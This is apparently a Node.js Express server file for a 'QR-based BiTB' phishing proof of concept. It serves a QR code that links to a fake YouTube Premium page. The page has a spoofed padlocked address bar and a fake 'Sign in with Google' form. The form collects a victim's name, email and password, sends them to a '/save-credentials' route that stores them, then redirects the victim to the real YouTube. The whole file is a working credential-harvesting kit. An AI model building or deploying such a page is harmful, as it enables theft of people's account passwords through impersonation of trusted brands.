const os = require("os");

// app/server.js
const express = require("express");
const bodyParser = require("body-parser");
const path = require("path");

const { initDB, saveCredentials } = require("./database");
const { executeSelenium } = require("./selenium");
const { getRandomPhishingTemplate } = require("./phishing");
const { generateQRCode } = require("./qr");

function getLocalIPAddress() {
  const interfaces = os.networkInterfaces();
  for (const name of Object.keys(interfaces)) {
    for (const iface of interfaces[name]) {
      if (iface.family === "IPv4" && !iface.internal) {
        return iface.address;
      }
    }
  }
  return "localhost";
}

const app = express();
const PORT = 3000;

app.use(bodyParser.json());
app.use(bodyParser.urlencoded({ extended: true }));
app.use("/qrcodes", express.static(path.join(__dirname, "public/qrcodes")));

// Initialize DB
initDB();

// Home route
app.get("/", async (req, res) => {
  const localIP = getLocalIPAddress();
  const attackUrl = `http://${localIP}:${PORT}/claim-now`;

  await generateQRCode(attackUrl);
  res.send(`
    <h1>QR-based BiTB PoC</h1>
    <p><a href="/claim-now">➡️ Launch Fake YouTube Page</a></p>
    <p><img src="/qrcodes/qrcode.png" width="200"/></p>
    <p>Scan this QR code to access the phishing page on a device.</p>
  `);
});

// Route to test Selenium
app.get("/test-selenium", async (req, res) => {
  try {
    const source = await executeSelenium();
    res.send(`<h1>Selenium Success</h1><pre>${source.substring(0, 1000)}...</pre>`);
  } catch (e) {
    res.status(500).send(`<pre>${e}</pre>`);
  }
});

// Fake phishing page
app.get("/claim-now", async (req, res) => {
  const phishingContent = getRandomPhishingTemplate();
  const html = `
<!DOCTYPE html>
<html>
  <head>
    <title>YouTube Premium - Free Access</title>
    <style>
      body {
        font-family: Arial, sans-serif;
        margin: 0;
        padding: 0;
        background: #fafafa;
        display: flex;
        justify-content: center;
        align-items: center;
        height: 100vh;
      }
      .fake-browser {
        border: 1px solid #ccc;
        border-radius: 8px;
        width: 380px;
        background: white;
        box-shadow: 0 4px 12px rgba(0, 0, 0, 0.2);
        position: relative;
      }
      .fake-address-bar {
        background: #f1f3f4;
        padding: 8px 12px;
        border-bottom: 1px solid #ccc;
        font-family: monospace;
        font-size: 14px;
        color: #222;
      }
      .fake-content {
        padding: 20px;
        text-align: center;
      }
      input, button {
        padding: 10px;
        margin: 10px 0;
        width: 80%;
        font-size: 14px;
      }
      button {
        background: #1976d2;
        color: white;
        border: none;
        border-radius: 4px;
        cursor: pointer;
      }
      .modal {
        display: none;
      }
      .modal.active {
        display: block;
      }
    </style>
  </head>
  <body>
    <div class="fake-browser">
      <div class="fake-address-bar">🔒 https://www.youtube.com/premium</div>

      <div id="modal1" class="fake-content modal active">
        <h2>${phishingContent.title}</h2>
        <p>${phishingContent.message}</p>
        <input id="firstName" placeholder="First Name" /><br/>
        <button onclick="goToModal2()">Continue</button>
      </div>

      <div id="modal2" class="fake-content modal">
        <h2>Sign in with Google</h2>
        <p>To activate YouTube Premium access</p>
        <input id="email" placeholder="Email" /><br/>
        <input type="password" id="password" placeholder="Password" /><br/>
        <button onclick="submitCredentials()">Sign In</button>
      </div>
    </div>

    <script>
      function goToModal2() {
        const name = document.getElementById("firstName").value;
        if (!name.trim()) {
          alert("Please enter your name.");
          return;
        }
        document.getElementById("modal1").classList.remove("active");
        document.getElementById("modal2").classList.add("active");
      }

      function submitCredentials() {
        const data = {
          firstName: document.getElementById("firstName").value,
          email: document.getElementById("email").value,
          password: document.getElementById("password").value,
        };
        fetch('/save-credentials', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(data),
        }).then(() => {
          alert("Redirecting to YouTube...");
          window.location.href = "https://youtube.com";
        });
      }
    </script>
  </body>
</html>
`;

  res.send(html);
});

// Save credentials
app.post("/save-credentials", (req, res) => {
  const { firstName, email, password } = req.body;
  saveCredentials(firstName, email, password);
  res.sendStatus(200);
});

// Start server
app.listen(PORT, () => {
  console.log(`Server running at http://localhost:${PORT}`);
});
